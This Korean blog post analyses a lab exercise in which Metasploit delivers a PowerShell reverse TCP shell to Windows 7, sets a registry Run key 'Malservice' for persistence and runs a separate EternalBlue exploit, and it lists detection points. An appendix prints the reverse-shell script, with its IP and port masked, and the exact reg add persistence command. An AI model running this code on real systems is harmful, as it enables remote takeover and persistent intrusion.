---
layout: post
title: "Metasploit 기반 Windows 7 PowerShell 역방향 셸과 지속성 분석"
date: 2026-12-17
categories: ["cyber-security", "OS", "Network"]
notion_source: "https://app.notion.com/p/powershell-438aa16a5aa4801b8c18cb408041e023"
---

# Metasploit 기반 Windows 7 PowerShell 역방향 셸과 지속성 분석

> 이 문서는 격리된 실습 환경에서 수집한 화면을 바탕으로 실행 흐름과 흔적을 정리한 기록이다. 스크린샷에서 확인되는 동작을 중심으로 작성했으며, 확인되지 않은 동작은 추정으로 단정하지 않는다.

## 1. 실습 개요

이번 실습에서는 Kali Linux의 Metasploit을 이용해 Windows 7 대상에서 PowerShell 기반 역방향 TCP 셸이 연결되는 과정을 관찰했다. 이어서 Windows 레지스트리의 자동 실행 항목을 확인하고, 재부팅 이후에도 `putty.exe` 프로세스가 나타나는지 Process Explorer로 확인했다.

여기서 흔히 '악성코드 주입'이라고 부를 수 있지만, 현재 스크린샷이 직접 보여주는 것은 **PowerShell 페이로드 실행과 명령 셸 연결, Run 키를 이용한 자동 실행**이다. 다른 프로세스의 메모리에 코드를 삽입하는 전형적인 프로세스 인젝션(API 기반 원격 스레드 생성 등)이 수행됐다는 증거는 이 화면들에서 확인되지 않는다.

### 실습 환경

| 구분 | 관찰된 값 |
| --- | --- |
| 공격/리스너 시스템 | Kali Linux |
| Kali 주소 | 192.168.2.50 |
| 대상 시스템 | Windows 7 |
| 대상 주소 | 192.168.2.181 |
| 역방향 TCP 포트 | 4444 |
| 대상 OS 표시 | Windows 7 Ultimate, 빌드 7601, Service Pack 1 |
| 주요 도구 | Metasploit, Regshot, Process Explorer, HFS |

### 전체 흐름

1. Kali에서 PowerShell 기반 역방향 셸 페이로드 파일을 준비한다.
2. Metasploit의 핸들러가 Kali의 TCP 포트에서 연결을 기다린다.
3. Windows 7에서 배치 파일이 실행되고, 대상이 Kali로 역방향 연결을 맺는다.
4. 연결이 성립하면 Metasploit에 대상 Windows의 명령 셸 세션이 표시된다.
5. 별도로 레지스트리 Run 항목과 `C:\\putty.exe` 파일을 확인한다.
6. Windows를 재시작한 뒤 Process Explorer에서 `putty.exe`가 다시 나타나는지 관찰한다.
7. 별도의 화면에서는 MS17-010(EternalBlue) 실습을 수행해 추가 명령 셸 세션이 열린 것을 확인한다.

## 2. Regshot을 이용한 변경 사항 비교

먼저 Regshot 1.9.0을 실행해 시스템 변경 전후를 비교할 준비를 했다. 비교 결과 화면에는 두 개의 레지스트리 키가 추가된 것으로 표시된다.

[분석 이미지 1 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#86a25cf23f754870be955ea7b900d358)

[분석 이미지 2 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#1c11f921e05749bbb2b46ed1600f065c)

결과에 표시된 경로는 `HKLM\\SYSTEM\\ControlSet001\\Enum\\Root\\LEGACY_PROCEXP152\\0000\\Control` 및 `HKLM\\SYSTEM\\CurrentControlSet\\Enum\\Root\\LEGACY_PROCEXP152\\0000\\Control`이다.

이름에 `PROCEXP152`가 포함되어 있으므로 Process Explorer의 드라이버/장치 등록 과정에서 생성된 항목일 가능성을 고려해야 한다. 따라서 이 두 키를 곧바로 이번 페이로드의 지속성 흔적으로 분류해서는 안 된다. 비교 전후에 Process Explorer를 실행했는지, 드라이버가 로드됐는지 함께 확인해야 한다.

## 3. PowerShell 역방향 셸 준비

Kali 화면에서는 `cmd/windows/reverse_powershell` 유형의 페이로드를 준비하고, 콜백 주소를 `192.168.2.50`, 포트를 `4444`로 설정한 흔적이 보인다. 생성 결과는 `PowerShell-3.bat` 파일로 저장되며 화면에 표시된 페이로드 크기는 1,225 bytes다.

[분석 이미지 3 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#2d350157b3374722b68d95ef6d49e62e)

Metasploit 콘솔에서는 `multi/handler`를 사용하고 동일한 페이로드 유형과 리스너 주소·포트를 설정한 상태에서 역방향 TCP 연결을 기다린다.

[분석 이미지 4 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#b6c8b1eef8484364b563fb3fa6052d53)

Windows 대상 폴더에는 `PowerShell-1.bat`부터 `PowerShell-7.bat`까지 여러 배치 파일이 보인다. 이 화면은 대상 측에 관련 파일이 존재한다는 점을 보여주지만, 파일 목록만으로 각 파일의 실행 여부까지 확인할 수 있는 것은 아니다.

[분석 이미지 5 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#4d418d5681f64a97bc02915757c9ec2c)

## 4. 역방향 TCP 연결과 PowerShell 동작

[분석 이미지 15 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#0724b81754b5460aa3c76a6d7c550aea)

Metasploit에서 확인한 reverse TCP 세션

핸들러 화면에는 대상 `192.168.2.181`에서 Kali `192.168.2.50:4444`로 연결된 세션이 열렸다고 표시된다. 이어서 Windows 명령 프롬프트의 배너와 프롬프트가 나타나므로, 대상에서 명령 셸을 사용할 수 있는 세션이 성립한 것을 확인할 수 있다.

화면에 기록된 PowerShell 스크립트의 핵심 동작은 다음과 같다.

- 숨김 창 및 프로필 미로드 옵션을 사용해 PowerShell을 시작한다.
- `System.Net.Sockets.TcpClient` 객체를 이용해 지정된 리스너에 TCP 연결을 요청한다.
- 대상에서 `cmd.exe` 프로세스를 시작한다.
- 표준 입력과 표준 출력을 리디렉션한다.
- TCP 스트림으로 수신한 데이터를 명령 셸의 입력으로 전달하고, 명령 셸의 출력을 다시 네트워크 스트림으로 전달한다.

즉, PowerShell 자체가 모든 명령을 처리하는 구조라기보다 PowerShell이 TCP 통신과 입출력 중계를 담당하고, 실제 명령 처리는 자식 `cmd.exe`가 수행하는 구조다.

[분석 이미지 6 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#222a11126b1849cb864e33648c66ff23)

이 흐름은 MITRE ATT&CK의 PowerShell 실행 기법인 [T1059.001 - PowerShell](https://attack.mitre.org/techniques/T1059/001/)과 관련된다.

## 5. 별도 실습: MS17-010(EternalBlue)

다음 두 화면은 앞의 PowerShell 역방향 셸과 구분해야 하는 별도의 실습이다. Metasploit 콘솔에서 Windows SMB의 MS17-010 관련 모듈을 선택한 흔적과 대상 `192.168.2.181`의 SMB 서비스에 대한 테스트 결과가 나타난다.

대상 OS 식별 결과는 Windows 7 Ultimate, 빌드 7601, Service Pack 1로 표시된다. 이어지는 결과 화면에는 익스플로잇이 성공적으로 완료됐다는 메시지와 두 번째 명령 셸 세션이 열린 기록이 보인다.

[분석 이미지 7 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#142f236adce14856992fa04414318f93)

[분석 이미지 8 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#4c33ae32c5b84b2eaff8d2d1cf92bbf7)

이 세션은 앞 절의 PowerShell 역방향 TCP 세션과 다른 세션이다. 두 결과를 하나의 페이로드 실행 과정으로 합쳐 해석하지 않는다.

## 6. 프로세스 트리와 파일 흔적

Process Explorer 화면에서는 `spoolsv.exe`, `cmd.exe`, `powershell.exe`, `putty.exe`가 계층적으로 표시된다. 화면의 트리 구조는 서비스 프로세스 아래에서 명령 셸과 PowerShell이 이어지고, 그 하위에 `putty.exe`가 나타나는 실행 관계를 관찰하는 자료다.

[분석 이미지 9 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#8360ab396d5142b4864b72f08a9497f7)

Windows 탐색기 화면에서는 `C:\\putty.exe` 파일이 확인된다. 화면에 표시된 크기는 약 8KB다. 파일명만으로 실제 PuTTY 정품인지, 이름만 바꾼 다른 실행 파일인지 판단할 수 없으므로 해시와 디지털 서명, 내부 PE 정보를 별도로 확인해야 한다.

[분석 이미지 10 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#0b14b74a289d42e881aa26d9e3e01141)

## 7. 레지스트리 Run 키를 이용한 자동 실행

레지스트리 편집기 화면에서는 다음 위치의 `Malservice` 값이 확인된다.

`HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run`

값의 데이터는 `cmd /c PowerShell ... ShellExecute('c:\\putty.exe')` 형태로 표시된다. 즉, Windows 로그인 시 Run 키가 명령을 실행하고, PowerShell과 COM 기반 ShellExecute를 거쳐 `C:\\putty.exe`를 시작하도록 구성한 흔적이다.

[분석 이미지 11 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#d0d106a5842d496ebfb6ee1e34590c75)

[분석 이미지 12 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#e64b66b134794da3a7427a6a6bfe7c55)

Run 키는 Windows 로그인 시 등록된 프로그램을 자동 실행하는 위치다. 따라서 이 방식은 부팅 초기 단계에서 실행되는 서비스 등록과는 구분해야 한다. HKLM 경로를 수정하려면 관리자 권한이 필요하다.

이 동작은 MITRE ATT&CK의 [T1547.001 - Registry Run Keys / Startup Folder](https://attack.mitre.org/techniques/T1547/001/)에 해당하는 지속성 기법과 연결된다.

## 8. 재부팅 이후 지속성 확인

Windows 재시작 화면을 통해 재부팅 과정을 확인했다.

[분석 이미지 13 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#e262005937974871826ec5f0049cff8e)

재시작 이후 Process Explorer 화면에서도 `putty.exe` 프로세스가 확인된다. 앞서 확인한 Run 키와 파일 경로를 함께 고려하면 로그인 이후 자동 실행이 발생했을 가능성을 뒷받침한다.

다만 프로세스가 존재한다는 사실만으로 Run 키가 해당 프로세스를 실행한 직접 원인이라고 완전히 증명되는 것은 아니다. 확정하려면 프로세스 시작 시각, 명령줄, 부모 PID, 레지스트리 값의 실행 데이터, 파일 생성 시각을 함께 대조해야 한다. 화면의 트리에서는 `explorer.exe` 아래에 `putty.exe`가 표시되는 것으로 보인다.

[분석 이미지 14 — Notion 원본에서 확인](https://app.notion.com/p/438aa16a5aa4801b8c18cb408041e023#af6e667c92ef4b00bdfd8a8c7e3435c9)

## 10. 보안 관점의 분석과 탐지 포인트

이번 화면에서 확인되는 주요 흔적은 다음과 같다.

| 관찰 지점 | 확인할 흔적 | 분석 의미 |
| --- | --- | --- |
| 레지스트리 | HKLM의 CurrentVersion\\Run, 값 이름 Malservice | 로그인 자동 실행 지속성 |
| 파일 시스템 | C:\\putty.exe | 실행 파일 생성·배치 여부 |
| 프로세스 | cmd.exe, powershell.exe, putty.exe | 비정상적인 부모-자식 프로세스 관계 |
| PowerShell | 숨김 실행 및 프로필 미로드 옵션 | 사용자에게 보이지 않는 스크립트 실행 가능성 |
| 네트워크 | 대상에서 192.168.2.50:4444로 향하는 TCP 연결 | 역방향 셸 통신 흔적 |
| 재부팅 이후 | 로그인 뒤 putty.exe 재등장 | Run 키 기반 지속성 여부 확인 |

실제 분석에서는 다음 자료를 함께 수집하는 것이 좋다.

- Run 키의 값 이름, 데이터, 마지막 수정 시각
- `C:\\putty.exe`의 SHA-256 해시, 디지털 서명, PE 메타데이터
- 프로세스 생성 시각, PID, PPID, 전체 명령줄
- 대상과 리스너 사이의 TCP 연결 기록
- 재부팅 전후의 Regshot 결과와 Process Explorer 프로세스 트리

특히 Regshot 결과의 `LEGACY_PROCEXP152` 항목은 Process Explorer 관련 드라이버 흔적일 가능성이 있으므로, 악성 페이로드가 만든 Run 키와 별도로 분류해야 한다.

## 11. 분석 소견

이번 실습에서는 PowerShell 프로세스의 TCP 연결과 명령 셸 연계, Run 키를 통한 자동 실행 흔적을 확인했다. 다만 화면만으로 모든 동작의 인과관계를 단정하기는 어렵기 때문에 프로세스 트리와 명령줄, 레지스트리 변경 시각, 네트워크 로그를 함께 대조할 필요가 있다. MS17-010은 별도 실습 결과로 구분했다.

## 부록. 기존 페이지에 기록된 실습 원본

아래 내용은 페이지에 저장되어 있던 원본 기록을 보존한 것이다. 분석·기록 목적의 참고 자료이며, 실습 환경 외부에서 실행하지 않는다.

<toggle heading="h2">
레지스트리 Run 값 등록 기록
</toggle>

```txt
reg add HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Malservice /t REG_SZ /d "cmd /c PowerShell (New-Object -com Shell.Application).ShellExecute('c:\\putty.exe');"
```

<toggle heading="h2">
기존 PowerShell 스크립트 원문
</toggle>

```powershell
powershell - w hidden - nop - c function RSC {
    if ($c.Connected - eq $true) {
        $c.Close()
    };
    if ($p.ExitCode - ne $null) {
        $p.Close()
    };
    exit;
};
$a = '[MASKED_IP]';
$p = '[MASKED_PORT]';
$c = New - Object system.net.sockets.tcpclient;
$c.connect($a, $p);
$s = $c.GetStream();
$nb = New - Object System.Byte[]$c.ReceiveBufferSize;
$p = New - Object System.Diagnostics.Process;
$p.StartInfo.FileName = '[MASKED_PROCESS]';
$p.StartInfo.RedirectStandardInput = 1;
$p.StartInfo.RedirectStandardOutput = 1;
$p.StartInfo.UseShellExecute = 0;
$p.Start();
$is = $p.StandardInput;
$os = $p.StandardOutput;
Start - Sleep 1;
$e = new - object System.Text.AsciiEncoding;
while ($os.Peek() - ne - 1) {
    $o += $e.GetString($os.Read())
};
$s.Write($e.GetBytes($o), 0, $o.Length);
$o = $null;
$d = $false;
$t = 0;
while (-not $d) {
    if ($c.Connected - ne $true) {
        RSC
    };
    $pos = 0;
    $i = 1;
    while (($i - gt 0) - and($pos - lt $nb.Length)) {
        $r = $s.Read($nb, $pos, $nb.Length - $pos);
        $pos += $r;
        if (-not $pos - or $pos - eq 0) {
            RSC
        };
        if ($nb[0..$($pos - 1)] - contains 10) {
            break
        }
    };
    if ($pos - gt 0) {
        $str = $e.GetString($nb, 0, $pos);
        $is.write($str);
        start - sleep 1;
        if ($p.ExitCode - ne $null) {
            RSC
        } else {
            $o = $e.GetString($os.Read());
            while ($os.Peek() - ne - 1) {
                $o += $e.GetString($os.Read());
                if ($o - eq $str) {
                    $o = ''
                }
            };
            $s.Write($e.GetBytes($o), 0, $o.length);
            $o = $null;
            $str = $null
        }
    } else {
        RSC
    }
};
```
